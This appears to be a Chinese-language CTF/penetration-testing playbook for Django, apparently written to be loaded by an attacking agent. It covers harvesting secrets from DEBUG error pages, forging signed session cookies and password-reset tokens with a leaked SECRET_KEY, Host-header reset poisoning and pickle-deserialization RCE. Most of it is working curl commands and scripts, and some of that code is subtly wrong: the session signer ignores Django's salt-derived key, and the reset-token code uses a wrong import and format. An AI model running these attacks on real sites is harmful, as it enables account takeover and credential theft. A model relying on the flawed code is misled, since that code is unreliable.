---
title: Django 配置与调试：DEBUG 泄露、SECRET_KEY 伪造与反序列化风险
categories: ["web"]
topics: ["Django DEBUG", "SECRET_KEY", "signed cookie", "ALLOWED_HOSTS", "pickle session"]
signals: ["django", "DisallowedHost", "SECRET_KEY", "csrftoken", "sessionid", "debug"]
load_when: 目标返回 Django 报错页或 admin 登录页，需要利用 DEBUG 信息泄露、伪造签名 cookie、或评估 session 反序列化风险时。
---

# Django 配置与调试：DEBUG 泄露、SECRET_KEY 伪造与反序列化风险

> **适用版本**：Django 1.8–5.x 的 `SECRET_KEY` 签名体系与 `DEBUG` 报错页结构基本一致；`PickleSerializer` 仅存在于 Django ≤1.11（2.0 起移除），1.6 起默认已改为 JSON。
> **最后更新**：2026-12-06
> **覆盖**：`DEBUG=True` 的技术 500/404 页信息泄露、`SECRET_KEY` 与 signed cookie/session 伪造、`ALLOWED_HOSTS`/Host 头问题、Django 模板注入与 autoescape、签名器与 pickle session 的反序列化风险
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Django 站点的指纹非常稳定：`csrftoken` cookie、`X-Frame-Options: DENY`、`/admin/login/` 的登录页、404 页脚注 `Django x.y`、静态资源 `/static/admin/css/base.css`。真正决定能不能打的是两个配置项：`DEBUG` 与 `SECRET_KEY` 是否泄露。

第一信号按价值排序：

1. 任意 404 返回「Page not found (404)」技术页，列出 `Using the URLconf defined in <proj>.urls` 与全部 URL pattern —— `DEBUG=True` 的**铁证**。
2. 任意 500 返回黄色/深色技术页，含 Traceback、Local vars、Settings、Request information。
3. 页面底部或报错里出现 `Django Version: 3.2.12`、`Exception Location: /app/views.py, line 42`。
4. `ALLOWED_HOSTS` 配错时，访问 IP 直接抛 `DisallowedHost at /`，报错页把 `ALLOWED_HOSTS` 的实际值打出来。
5. `sessionid` cookie 存在且不是 DB 随机串（长度 > 60、含 `:` 分隔）→ 用了 `signed_cookies` 后端。

5 分钟命令清单（bash）：

```bash
T=http://target

# 1) 触发 404 技术页，看 URLconf 与 DEBUG
curl -sS "$T/__no_such_path__" -o /tmp/d404.html -w '%{http_code}\n'
grep -oE 'Using the URLconf defined in [^ ,]+|Django Version: [0-9.]+' /tmp/d404.html | sort -u

# 2) 触发 500（找一个会抛异常的参数），看 Settings / Local vars
curl -sS "$T/?id=1%27" -o /tmp/d500.html -w '%{http_code}\n'
grep -oE 'SECRET_KEY|DATABASES|Exception Location|ALLOWED_HOSTS' /tmp/d500.html | sort -u

# 3) 看 session cookie 形态，判断后端
curl -sS -I "$T/" | grep -i 'set-cookie'

# 4) Host 头测试：看是否回显或抛 DisallowedHost
curl -sS -H 'Host: evil.example.com' "$T/" -o /dev/null -w '%{http_code}\n'
curl -sS -H 'X-Forwarded-Host: evil.example.com' "$T/" -o /dev/null -w '%{http_code}\n'

# 5) debug toolbar（若装了）
for p in /__debug__/ /__debug__/render_panel/ /admin/doc/; do
  curl -sS -o /dev/null -w "$p %{http_code}\n" "$T$p"
done
```

| 现象 | 推断 |
| --- | --- |
| 404 页列出 URLconf 与全部路由 | `DEBUG=True`，可继续挖 Settings 与源码 |
| 500 页 Settings 里 `SECRET_KEY: '********************'` | Django 做了脱敏，但键名可见；找别的泄露点（源码、SSTI、`.env`、Git） |
| 500 页 Settings 里 `DATABASES` 显示明文 `PASSWORD` | 脱敏只匹配顶层键名，嵌套字典常漏，直接拿 DB 凭据 |
| `sessionid` 形如 `eyJ...:1kZ...:abc...`（含冒号） | `signed_cookies` 后端，`SECRET_KEY` 一泄露即可任意伪造 |
| `Host: evil` 返回 400 `DisallowedHost` | `ALLOWED_HOSTS` 生效；错误页反而泄露了白名单内容 |
| `Host: evil` 返回 200 且页面里出现该域名 | Host 头被使用（`request.get_host()`），可做密码重置/缓存投毒 |
| `/__debug__/` 200 | django-debug-toolbar 暴露，SQL、headers、settings 面板全可读 |

> 「404 技术页 = DEBUG=True」**已验证**（`DEBUG=False` 时只返回纯文本 404）；「嵌套 PASSWORD 一定明文」**需实测**，取决于 Django 版本与 `SafeExceptionReporterFilter` 的实现。

## 核心知识点

### DEBUG=True 到底泄露了什么

技术 500 页（`django.views.debug.technical_500_response`）由这些块组成，每块都是独立泄漏面：

| 区块 | 内容 | 价值 |
| --- | --- | --- |
| Exception | 异常类型、值、位置 | 直接给出源码绝对路径与行号 |
| Traceback | 每一帧的源码行 + 局部变量 | 常有 DB 连接、token、用户对象、明文密码变量 |
| Request information | META（全部请求头、Cookie）、GET/POST、FILES | 会话、内网地址、反代信息 |
| Settings | 全部大写配置（脱敏后） | 键名可见；嵌套值常漏脱敏 |
| Django/Python | 版本、可执行路径、server time | 版本指纹 |
| URLconf | `Using the URLconf defined in x.urls` + 路由表 | 隐藏接口、debug 路由 |
| SQL queries | 若 `connection.queries` 被 dump | 表名、字段、原始 SQL |

技术 404 页更轻，但会列出**全部 URL pattern**（含命名、正则、view 路径），常常直接暴露 `/debug/`、`/internal/`、`/api/v1/flag` 这类不该被看到的入口。

`DEBUG=True` 的其它副作用：静态文件由 Django 自己 serve（`/static/` 可列目录的情况存在）、`ALLOWED_HOSTS` 校验放宽到 `localhost/127.0.0.1/[::1]`、异常不吞（直接回显）。

### SECRET_KEY 的用途清单

`SECRET_KEY` 是 Django 的「根密钥」，泄露后这些都能伪造：

1. **session**（`signed_cookies` 后端时是整个 session 的完整载荷；DB/cache 后端只是 session key 的签名，价值低）。
2. **密码重置 token**（`PasswordResetTokenGenerator`，可直接生成任意用户的 reset 链接）。
3. **messages**（cookie 存储的 `messages` 是签名的，可注入任意消息内容）。
4. **`signing.dumps/loads`** 的所有业务数据（下载链接、邀请码、优惠券、`?token=` 参数）。
5. **CSRF token 的掩码**（`_mask_cipher_secret`），但 CSRF 还绑定 session，单有 key 不足以绕过全部场景。

泄露渠道：源码仓库、`.env`、`settings.py` 默认值未改、`docker-compose.yml`、DEBUG 页 Local vars、SSTI 读 `settings`、Git 历史、备份文件、`/static/` 下的源码映射。

### signed cookie / session 的编码格式

`django.contrib.sessions.backends.signed_cookies` 下，`sessionid` 的值是：

```
<base64url(zlib(json))>:<base64url(timestamp)>:<base64url(hmac-sha256)>
```

派生代码（`django/core/signing.py`）：

```python
def dumps(obj, key=None, salt="django.core.signing", serializer=JSONSerializer(), compress=False):
    return TimestampSigner(key, salt=salt).sign(serializer.dumps(obj))

# Signer.sign:
#   base64.urlsafe_b64encode(serializer.dumps(obj))  -> payload
# TimestampSigner.sign: payload + ":" + b64(timestamp) + ":" + signature
```

`SECRET_KEY` 已知 → 用同一 `salt`（`django.contrib.sessions.backends.signed_cookies`）重签任意 dict 即可。`sessionid` 里的 JSON 是**明文 base64**，不是加密，所以拿到 cookie 就能看到 `_auth_user_id`、`is_staff` 等字段——只是改不了。

### 认证 session 的二次校验：`_auth_user_hash`

只改 `_auth_user_id` 不够。`django.contrib.auth.get_user()` 会校验：

```python
session_hash = request.session.get("_auth_user_hash")
session_auth_hash = user.get_session_auth_hash()   # salted_hmac(key_salt, user.password, sha1).hexdigest()
constant_time_compare(session_hash, session_auth_hash)
```

`get_session_auth_hash()` 的输入是**用户密码哈希字符串**，不是明文密码。所以：

- 知道 `SECRET_KEY` + 目标用户的 `password` 哈希 → 可伪造任意用户登录。
- 只知道 `SECRET_KEY` → 可伪造未登录态、改 `is_staff` 之类只读字段，但过不了 `_auth_user_hash`，Django 会 `session.flush()` 把你踢回匿名。
- 目标模型没实现 `get_session_auth_hash`（自定义用户模型漏了）→ 不校验，直接过。

这是 Django session 伪造最容易翻车的地方，务必先确认是否需要 password 哈希。

### ALLOWED_HOSTS 与 Host 头

`ALLOWED_HOSTS` 的作用是防止 Host 头投毒。判定规则：

- `DEBUG=False` + 空 `ALLOWED_HOSTS` → 所有请求 `DisallowedHost`（Django ≥1.10 的行为）。
- `DEBUG=True` + 空 → 只允许 `localhost`、`127.0.0.1`、`[::1]`。
- 配 `['*']` → 任意 Host 通过，等于没配。
- `USE_X_FORWARDED_HOST=True` → 信任 `X-Forwarded-Host`，反代没覆盖该头时可被客户端控制。

Host 头被 `request.get_host()` 消费的地方就是攻击点：密码重置邮件的链接、绝对 URL 生成、缓存键、多租户站点选择（`django.contrib.sites`）、OAuth 回调。典型利用是「密码重置链接指向攻击者域名」→ 受害者点开 → token 落到攻击者手里。

注意：`DisallowedHost` 报错页本身会打印 `ALLOWED_HOSTS` 的配置值，这算一个「配置泄露」小坑。

### Django 模板注入与 autoescape 的真实边界

Django 模板语言（DTL）**不是** Jinja2：不能调用任意函数、不能 `__class__` 链、不能 `os.popen`。所以「Django SSTI 直接 RCE」基本是伪命题，真实可用的面是：

- `{% debug %}`：把整个渲染上下文 `pprint` 出来（需 `DEBUG=True`），常泄露 `settings`、`request`、业务对象。
- `{{ settings.SECRET_KEY }}`：仅当模板上下文里有 `settings` 对象——DTL 默认没有，但 `django.template.context_processors.debug` 在 `DEBUG=True` 且 `INTERNAL_IPS` 命中时会塞入 `sql_queries`；`settings` 需要自己显式加。别默认它可用。
- `{{ request.META }}`：需要 `django.template.context_processors.request`（`startproject` 默认包含），能读到全部请求头、Cookie、`REMOTE_ADDR`，是内网探测与 header 注入的信息源。
- `{% include %}` 动态模板名：`{% include user_input %}` 可加载模板目录下的任意模板文件（路径穿越受限），能读模板源码（含硬编码密钥）。
- `{% ssi %}`（老版本）：曾允许包含任意文件路径，受 `ALLOWED_INCLUDE_ROOTS` 限制，Django 1.10 起移除，属**仅推测**的历史面。

autoescape 是另一回事：`{{ x }}` 默认转义 `<>&"'`，`|safe`、`{% autoescape off %}`、`mark_safe` 会关闭转义 → XSS。它不构成 SSTI，但「XSS + admin cookie」在 CTF 里经常是拿 flag 的最后一步。

### 反序列化：签名器不是 pickle

`django.core.signing` 自 1.6 起默认 `JSONSerializer`，`loads()` 只做 `json.loads`，**不会**触发 pickle。真正的反序列化风险在这几处：

1. `SESSION_SERIALIZER = "django.contrib.sessions.serializers.PickleSerializer"`（Django ≤1.11 才有）——session 数据被 pickle，配合 `signed_cookies` 或可控 cache，签名通过即 `pickle.loads` → RCE。
2. cache 后端（Redis/Memcached）默认用 pickle 序列化：只要能写 cache（cache poisoning、SSRF 打内网 Redis），就能反序列化。
3. `django.core.serializers.deserialize()` 处理不可信 XML/YAML（`yaml.load` 老版本）载荷。
4. 业务代码自己 `pickle.loads(request.COOKIES[...])`。

判定路径：读 `settings.py` 的 `SESSION_SERIALIZER`、`SESSION_ENGINE`、`CACHES`；或从 DEBUG 页 Settings 块直接看。没有源码时，用行为判断：把 `sessionid` 解出来的 JSON 改动一个字符后重签，若服务端报 `unsafe legacy pickle` 之类错误，说明是 pickle。

## 攻击链与解题流程

### Step 1

**目的**：确认 `DEBUG=True`，拿到 URLconf、版本、源码路径。

**命令**：

```bash
T=http://target
curl -sS "$T/__nope__" -o /tmp/d404.html -w '%{http_code}\n'
grep -oE 'Using the URLconf defined in [^ ,]+' /tmp/d404.html
grep -oE '\^[a-zA-Z0-9_/<>:-]+' /tmp/d404.html | head -40
grep -oE 'Django Version: [0-9.]+' /tmp/d404.html
```

**前提**：`DEBUG=True`；URL 路由里没有自定义 404 handler 覆盖技术页。

**失败分支**：

- 纯文本 404 → `DEBUG=False`，转 Step 2 从别处找 `SECRET_KEY`（源码泄露、`/static/`、`.git`）。
- 404 页是自定义模板 → 技术页被 `handler404` 覆盖，但 500 页通常仍会暴露，找一个会抛异常的接口。
- 全站 403（WAF）→ 试 `X-Forwarded-For: 127.0.0.1`、`X-Real-IP`，部分中间件按内网放行。

### Step 2

**目的**：从 500 页的 Settings / Local vars 里捞出 `SECRET_KEY`、DB 凭据、内部接口。

**命令**：

```bash
curl -sS "$T/api/1?x=%27" -o /tmp/d500.html -w '%{http_code}\n'
grep -nE 'SECRET_KEY|DATABASES|PASSWORD|EMAIL_HOST|AWS_|Exception Location' /tmp/d500.html | head -20
python3 - <<'PY'
import re, html
s = open('/tmp/d500.html', encoding='utf-8', errors='replace').read()
for m in re.finditer(r'<tr><th>(SECRET_KEY|DATABASES|ALLOWED_HOSTS)</th><td><pre>(.*?)</pre>', s, re.S):
    print(m.group(1), '=>', html.unescape(m.group(2))[:400])
PY
```

**前提**：能触发一个未捕获异常；`DEBUG=True`。

**失败分支**：

- 值被 `********************` 脱敏 → 找 Local vars 里名字不含 KEY/SECRET 的变量，或看 `DATABASES` 嵌套字典是否漏脱敏。
- 页面没有 Settings 块 → 版本较老或 `DEBUG` 页被裁；直接 `grep SECRET` 全文。
- 500 被全局 `handler500` 接管 → 回到 Step 1 用 404 页的 URLconf 找 `/debug/`、`/settings/` 之类自定义端点。

### Step 3

**目的**：拿到 `SECRET_KEY` 后，判断 session 后端并离线伪造。

**命令**：

```bash
# 3.1 看 sessionid 形态
curl -sS -I "$T/" | tr -d '\r' | grep -i 'set-cookie'
# 3.2 解码（脚本见「工具与脚本模板」）
python3 django_session.py decode '<sessionid 值>'
# 3.3 重签
python3 django_session.py sign '<SECRET_KEY>' '{"_auth_user_id":"1","_auth_user_backend":"django.contrib.auth.backends.ModelBackend"}'
```

**前提**：`SESSION_ENGINE` 是 `signed_cookies`（cookie 值含冒号、长度 > 60），否则 cookie 只是 DB key 的签名，伪造无意义。

**失败分支**：

- cookie 是 32 位随机串 → DB/cache 后端，伪造无效；转去 SQL 注入或密码重置 token 伪造。
- 重签后访问被踢回匿名 → `_auth_user_hash` 校验失败（见「核心知识点」），需要 password 哈希。
- 报 `BadSignature` → `salt` 用错，session 的 salt 必须是 `django.contrib.sessions.backends.signed_cookies`。

### Step 4

**目的**：用已知 `SECRET_KEY` 伪造密码重置 token 或业务签名参数，绕过登录。

**命令**：

```python
# 重放 PasswordResetTokenGenerator 的算法
from django.core.signing import salted_hmac, TimestampSigner
import base64, time

def reset_token(secret, user_id, password_hash, email, last_login_ts, ts=None):
    ts = ts or int(time.time())
    value = f"{user_id}{password_hash}{ts}{email}{last_login_ts}"
    return salted_hmac("django.contrib.auth.tokens.PasswordResetTokenGenerator",
                       value, secret=secret).hexdigest()[:20]
# uidb64 用 urlsafe base64，token 拼进 /reset/<uidb64>/<token>/ 即可
```

**前提**：目标用默认 `PasswordResetTokenGenerator`；知道用户 pk、password 哈希、email、`last_login`（未登录过则为空）。

**失败分支**：

- 链接 400 `invalid token` → `last_login` 或 `email` 猜错，逐项替换重算。
- 自定义 token generator → 必须读源码，不能盲算。
- 站点禁用了重置路由 → 转 Step 5 的 pickle 路线。

### Step 5

**目的**：确认是否存在 pickle 反序列化面，并评估能否升级为 RCE。

**命令**：

```bash
# 5.1 从 DEBUG 页 Settings 看序列化器
grep -oE 'SESSION_SERIALIZER[^<]{0,120}' /tmp/d500.html
# 5.2 从 cookie 解出的 JSON 是否含非标准类型（pickle 会带 \x80 头，base64 后以 gA 开头）
grep -oE 'sessionid=[^;]+' /tmp/d500.html | head -1
```

**前提**：`SESSION_SERIALIZER` 为 `PickleSerializer`（Django ≤1.11），或 cache 后端可控。

**失败分支**：

- 是 JSON 序列化 → 无 pickle 面，别硬套 `pickle.loads` 载荷。
- 版本 ≥2.0 → `PickleSerializer` 已移除，转业务代码里的 `pickle.loads`（需审计源码）。
- 能写 Redis 但不知道 key 前缀 → Django cache key 默认带 `:1:` 版本前缀，用 `django.core.cache` 生成同格式 key。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `DEBUG=False` 但 `SECRET_KEY` 在源码 | Git 泄露、`/static/js/app.js.map` | 直接读源码，跳过报错页 |
| `ALLOWED_HOSTS=['*']` | 常见偷懒配置 | Host 头任意改，做密码重置投毒或绝对 URL 注入 |
| `USE_X_FORWARDED_HOST=True` | 反代未覆盖该头 | `X-Forwarded-Host: evil` 直接控制 `get_host()` |
| 自定义用户模型无 `get_session_auth_hash` | 老项目/手写模型 | 伪造 session 不需要 password 哈希，直接过 |
| `SESSION_ENGINE=signed_cookies` + `PickleSerializer` | Django ≤1.11 | 签名 + pickle 双条件满足 → RCE |
| `{% debug %}` 可用 | `DEBUG=True` + 模板可控 | 一次请求 dump 上下文，常含 `settings` 与 `request` |
| `{{ request.META }}` 可读 | 默认 `request` context processor | 读全部 header，找内网地址与调试头 |
| `|safe` / `{% autoescape off %}` | 模板拼接用户输入 | 由 SSTI 误判转为 XSS，偷 admin session |
| debug toolbar 暴露 | `INTERNAL_IPS` 配成 `0.0.0.0/0` | `/__debug__/` 面板可看 SQL、settings、模板 |
| `DisallowedHost` 报错页 | Host 不在白名单 | 报错页打印 `ALLOWED_HOSTS` 值，反向确认配置 |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python3 | ≥3.8 | 解/签 session | 纯标准库可实现 |
| Django | 与目标同大版本 | 复用 `signing` 逻辑 | `pip install django==3.2.*` |
| django-unsign（自写） | - | 命令行解签 | 见下方模板 |
| sqlmap | ≥1.7 | 拿 password 哈希 | 伪造 session 的前置 |
| Burp Suite | ≥2023 | Host 头、cookie 重放 | 可选 |

### 模板一：Django session 解码/重签（不依赖 Django）

```python
#!/usr/bin/env python3
# django_session.py decode <cookie>
# django_session.py sign <SECRET_KEY> '<json>' [salt]
import base64, hashlib, hmac, json, sys, time, zlib

SALT = "django.contrib.sessions.backends.signed_cookies"

def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def decode(cookie):
    payload, ts, sig = cookie.rsplit(":", 2)
    raw = b64d(payload)
    if raw[:1] == b"\x78":
        raw = zlib.decompress(raw)
    return json.loads(raw), int.from_bytes(b64d(ts), "big"), sig

def sign(secret, obj, salt=SALT):
    payload = b64e(json.dumps(obj, separators=(",", ":")).encode())
    ts = b64e(int(time.time()).to_bytes(8, "big"))
    mac = hmac.new(secret.encode(), f"{payload}:{ts}".encode(), hashlib.sha256).digest()
    return f"{payload}:{ts}:{b64e(mac)}"

if __name__ == "__main__":
    if sys.argv[1] == "decode":
        data, ts, _ = decode(sys.argv[2])
        print(json.dumps(data, ensure_ascii=False, indent=2), "\nts =", ts)
    else:
        salt = sys.argv[4] if len(sys.argv) > 4 else SALT
        print(sign(sys.argv[2], json.loads(sys.argv[3]), salt))
```

> 时间戳在 Django 里是 8 字节大端（`struct.pack(">Q", ts)`），不是 4 字节。签错会导致 `Signature expired`，这是高频坑。

### 模板二：DEBUG 页 Settings 提取器

```python
#!/usr/bin/env python3
# debug_dump.py /tmp/d500.html
import html, re, sys

s = open(sys.argv[1], encoding="utf-8", errors="replace").read()
rows = re.findall(r"<tr><th>(.*?)</th><td><pre>(.*?)</pre></td></tr>", s, re.S)
for k, v in rows:
    k = html.unescape(k).strip()
    v = html.unescape(v)
    if any(x in k.upper() for x in ("SECRET", "KEY", "DATABASE", "PASSWORD", "TOKEN", "AWS", "EMAIL")):
        print(f"{k} = {v[:600]}")
print("--- locals containing secrets ---")
for m in re.finditer(r"<h3>Local vars</h3>.*?</table>", s, re.S):
    for line in re.sub(r"<[^>]+>", " ", m.group(0)).splitlines():
        if re.search(r"(secret|key|pass|token)", line, re.I):
            print(line.strip()[:300])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `DEBUG=False` 的自定义 404 当成技术页 | 没有 Settings 块，误判 | 找 `Using the URLconf defined in` 字样，没有就不是技术页 |
| 伪造 session 只改 `_auth_user_id` | 访问后仍匿名 | 检查是否要 `_auth_user_hash`，需要 password 哈希 |
| 时间戳按 4 字节签 | `Signature expired` 或 `BadSignature` | Django 用 `struct.pack(">Q", ts)`，8 字节 |
| 用 Jinja2 的 payload 打 Django 模板 | `{{7*7}}` 回显原文 | DTL 不支持函数调用，只做 `{% debug %}`/`{{ request.META }}` |
| 以为 `{{ settings.SECRET_KEY }}` 总能读到 | 渲染成空 | 需要上下文显式含 `settings`，DTL 默认不含 |
| 把 `X-Forwarded-Host` 当 `Host` | 无效果 | 需 `USE_X_FORWARDED_HOST=True` 才消费该头 |
| 以为 `signing.loads` 会 pickle | 构造 pickle 载荷打不通 | 默认 `JSONSerializer`，pickle 只在显式 `PickleSerializer` 场景 |
| `SECRET_KEY` 脱敏就放弃 | 漏掉嵌套字典明文 | 看 `DATABASES`/`EMAIL_*` 的嵌套值，脱敏只匹配顶层键名 |
| 重置 token 忽略 `last_login` | token 恒无效 | 未登录用户 `last_login` 为空串，参与哈希 |
| 用旧版 `ALLOWED_HOSTS` 规则推断 | 空配置下仍被 400 | Django ≥1.10 空配置不再放行任意 Host |

## 进阶方向

- **`SECRET_KEY` 泄露后的全量利用面**：把项目里所有 `signing.dumps` 调用点列出来，逐个重放（下载 token、邀请码、`?next=` 签名、支付回调）。
- **SSTI 到配置读取**：若业务把用户输入塞进 `Engine.from_string`，先 `{% debug %}` 或 `{{ request.META }}`，再找注入点能否读 `settings`。
- **debug toolbar 深度利用**：`/__debug__/render_panel/?store_id=...` 可重放历史请求的 SQL 与 headers；`SQLPanel` 在 `DEBUG` 下会记录全部查询。
- **pickle 链**：`SESSION_SERIALIZER=pickle` + 可控 session → `pickle.loads` 走 `__reduce__`；构造时注意 Django 对 session 值的 `encode` 会先 `PickleSerializer().dumps(dict)`。
- **多租户 Host 路由**：`django-hosts`/`django-sites` 按 Host 选站点，Host 头可控时可能读到别的租户数据。
- **防御视角**：`DEBUG=False`、`SECRET_KEY` 从环境变量注入并轮换、`ALLOWED_HOSTS` 精确配置、`SESSION_COOKIE_SECURE/HTTPONLY`、禁用 `PickleSerializer`。

## 参考来源

1. Django 文档 — Settings: `DEBUG` / `ALLOWED_HOSTS` / `SECRET_KEY` — https://docs.djangoproject.com/en/stable/ref/settings/（访问于 2026-12-06）
2. Django 文档 — Sessions 后端与序列化器 — https://docs.djangoproject.com/en/stable/topics/http/sessions/（访问于 2026-12-06）
3. Django 源码 — `django/core/signing.py` — https://github.com/django/django/blob/main/django/core/signing.py（访问于 2026-12-06）
4. Django 源码 — `django/views/debug.py`（技术 500 页与脱敏） — https://github.com/django/django/blob/main/django/views/debug.py（访问于 2026-12-06）
5. Django 文档 — 模板语言与 autoescape — https://docs.djangoproject.com/en/stable/ref/templates/language/（访问于 2026-12-06）
6. Django 文档 — 密码重置与 `PasswordResetTokenGenerator` — https://docs.djangoproject.com/en/stable/topics/auth/customizing/（访问于 2026-12-06）
7. Django 安全公告列表 — https://www.djangoproject.com/weblog/（访问于 2026-12-06）
8. HackTricks — Django 章节 — https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/django.html（访问于 2026-12-06）
9. PayloadsAllTheThings — Django 相关载荷 — https://github.com/swisskyrepo/PayloadsAllTheThings（访问于 2026-12-06）
